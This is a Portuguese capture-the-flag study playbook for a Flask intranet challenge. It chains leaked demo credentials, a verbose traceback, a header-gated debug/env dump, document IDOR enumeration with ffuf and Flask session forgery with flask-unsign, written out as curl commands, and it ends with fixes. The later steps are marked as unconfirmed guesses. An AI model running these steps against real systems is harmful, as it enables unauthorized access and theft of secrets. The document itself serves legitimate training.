# mt2 — Dinastia Intranet: conta demo no HTML → traceback com `X-DL-Debug` → `debug/env` → IDOR nos documentos

> Playbook reconstruído a partir do segundo write-up (um colega que **não** chegou à flag). Os passos
> até ao traceback estão confirmados ([log](../evidence/logs/mt2-intranet.md),
> [screenshot](../evidence/screenshots/mt2-directory.png)); o resto são ramos por ordem de
> probabilidade, guiados pelos CWEs.

| | |
|---|---|
| Tipo | broken auth / infoleak / access control |
| Alvo | `http://mt2.chal.deti:8077` (gunicorn, Flask) |
| CWEs dados | CWE-200, CWE-209, CWE-538, CWE-540, CWE-639 |
| Dificuldade | ? |
| Flag | não obtida |

## TL;DR (para o exame)

A página de login imprime `demo` / `demo123` ("remove before production") → entrar. No "Reports",
`?year=` com texto rebenta um `int()` e o traceback do Flask diz **"Use debug/env with
X-DL-Debug"** → pedir o endpoint `debug/env` com o header `X-DL-Debug`. Com o que daí sair (chave,
credenciais) ou diretamente: **IDOR** (CWE-639) nos documentos/utilizadores — o diretório mostra
UIDs 1–6 e `p.matos` (NOC, uid 1) tem 1 documento → ler os documentos dos outros UIDs. Objetivo
final provável: "Admin · NOC".

## Como reconhecer

- CWE-540 (informação sensível no código-fonte) → ler o HTML de **todas** as páginas: a conta demo
  está no `<p class="login-hint">`.
- CWE-209 (erro com informação) → provocar erros de tipo (texto onde se espera um número).
- CWE-538 (ficheiro/diretório exposto) + CWE-200 → um endpoint de debug/env que despeja config.
- CWE-639 (autorização por uma chave que o utilizador controla) → ids de utilizador/documento no URL.
- Diretório "Who is who" com coluna **Documents** por UID = convite a pedir os documentos de outro UID.

## Como confirmar (é vulnerável?)

| Envia | Vês | Conclusão |
|---|---|---|
| `curl -s $T/login \| grep -i hint` | `demo` / `demo123` (ticket DL-2245) | credenciais no HTML (CWE-540/798) |
| login `demo:demo123` | entra como `n.demo · People Ops` (uid 2, 5 documentos) | foothold |
| login `a' -- #` | "invalid credentials" | o login **não** é SQL (não insistir) |
| `/reports?year=aaaa` (com sessão) | traceback: `app.py, line 261, in report` → `int(request.args["year"])`, `--- frame locals ---`, **`Use debug/env with X-DL-Debug`** | CWE-209 confirmado; `year` não é SQLi (rebenta antes de chegar à BD) |
| `curl -si -b j -H 'X-DL-Debug: 1' $T/debug/env` | JSON/texto com variáveis (`SECRET_KEY`, `ADMIN_…`, `FLAG`?) vs 404/403 sem o header | debug exposto (CWE-200/538) |
| pedir um documento teu, depois o mesmo URL com o id/uid de outro | o documento do outro | IDOR (CWE-639) |

## Passo a passo

### 1. Entrar
```bash
export T=http://mt2.chal.deti:8077
curl -s $T/login | grep -iE 'hint|demo|<!--'
curl -s -c j -b j -d 'username=demo&password=demo123' $T/login -o /dev/null -w '%{http_code} %{redirect_url}\n'
```

### 2. Mapear (com a sessão)
Abrir Home, Documents, Directory, Reports, Admin · NOC e guardar **os URLs dos links** (F12 →
Network). O que interessa: como um documento é pedido (`/documents/<id>`, `/doc?id=`,
`/documents?uid=`, `/api/…`) e que parâmetros tem o Reports.

### 3. O header de debug
O traceback diz literalmente o caminho e o header. Tentar as variações até uma responder:
```bash
for p in debug/env debug env _debug/env api/debug/env admin/debug/env; do
  for v in 1 true on yes; do
    echo "$(curl -s -o /dev/null -w '%{http_code} %{size_download}' -b j -H "X-DL-Debug: $v" "$T/$p") $p $v"
  done
done
curl -s -b j -H 'X-DL-Debug: 1' "$T/reports?year=x"      # o próprio traceback pode ficar mais verboso (frame locals preenchidos)
```
Com ffuf (só os caminhos que mudam com o header):
`ffuf -u $T/FUZZ -w wordlists/web/common.txt -H 'X-DL-Debug: 1' -b "session=<cookie>" -mc all -fc 404`.
O que procurar no dump: `SECRET_KEY` (→ forjar a sessão Flask como admin com `flask-unsign`),
credenciais do admin/NOC, caminho da flag, a própria flag.

### 4. IDOR nos documentos (CWE-639)
```bash
seq 0 50 > ids.txt
ffuf -u "$T/documents/FUZZ" -w ids.txt -b "session=<cookie>" -mc 200            # adapta ao formato do URL real
ffuf -u "$T/documents?uid=FUZZ" -w ids.txt -b "session=<cookie>" -mc 200 -fs <tamanho da tua lista>
```
Primeiro o uid 1 (`p.matos`, NOC, 1 documento — o mais suspeito), depois todos. Experimentar
também: id no corpo em vez do URL, `.json`, `?verbose=true`, outro verbo (`PUT`/`DELETE`).

### 5. Admin · NOC
Com a chave (passo 3) forjar uma sessão de admin, ou usar credenciais encontradas nos documentos
(passo 4). Ver se a página só está **escondida** (pedir o URL diretamente) ou se exige papel.

## Payload / exploit final (provável)

```bash
curl -s -b j -H 'X-DL-Debug: 1' $T/debug/env | grep -iE 'flag|secret|key|pass'
flask-unsign --sign --cookie "{'uid': 1, 'username': 'p.matos', 'role': 'admin'}" --secret '<SECRET_KEY do dump>'
```
(os nomes dos campos da sessão vêm de `flask-unsign --decode --cookie '<a tua sessão>'`.)

## Porque funciona

A conta de teste ficou no HTML de produção; o modo debug está ligado e o handler de erros mostra o
traceback e o **nome do mecanismo de debug**; o endpoint de debug só confia num header que qualquer
cliente pode enviar; e os documentos são devolvidos pelo id pedido sem verificar o dono.

## Correção

Remover a conta demo e qualquer credencial do HTML; `DEBUG=False` e página de erro genérica;
apagar o endpoint `debug/env` (um header não é autenticação); verificar no servidor que o documento
pertence ao utilizador da sessão em cada pedido.

## Becos sem saída / notas

- SQLi no login e no `year` não dá nada: o `year` vai para `int()` e rebenta **antes** da BD. Ler o
  traceback em vez de continuar a mandar `' -- #`.
- O colega viu o hint do `X-DL-Debug` e **não o enviou**. Lição: quando um erro te diz o nome de
  um parâmetro/header/caminho, é o próximo passo, não ruído.

## Notas relacionadas

- [source-comments](../../../02-info-leak/source-comments.md) · [verbose-errors](../../../02-info-leak/verbose-errors.md) · [debug-endpoints](../../../02-info-leak/debug-endpoints.md)
- [idor](../../../04-access-control/idor.md) · [client-side-trust → signed framework cookies](../../../03-auth/client-side-trust.md#signed-framework-cookies)
- paths: [recon-leak](../../../paths/recon-leak.md) · [auth-escalate §4 IDOR](../../../paths/auth-escalate.md#4-objects-by-id-idor)
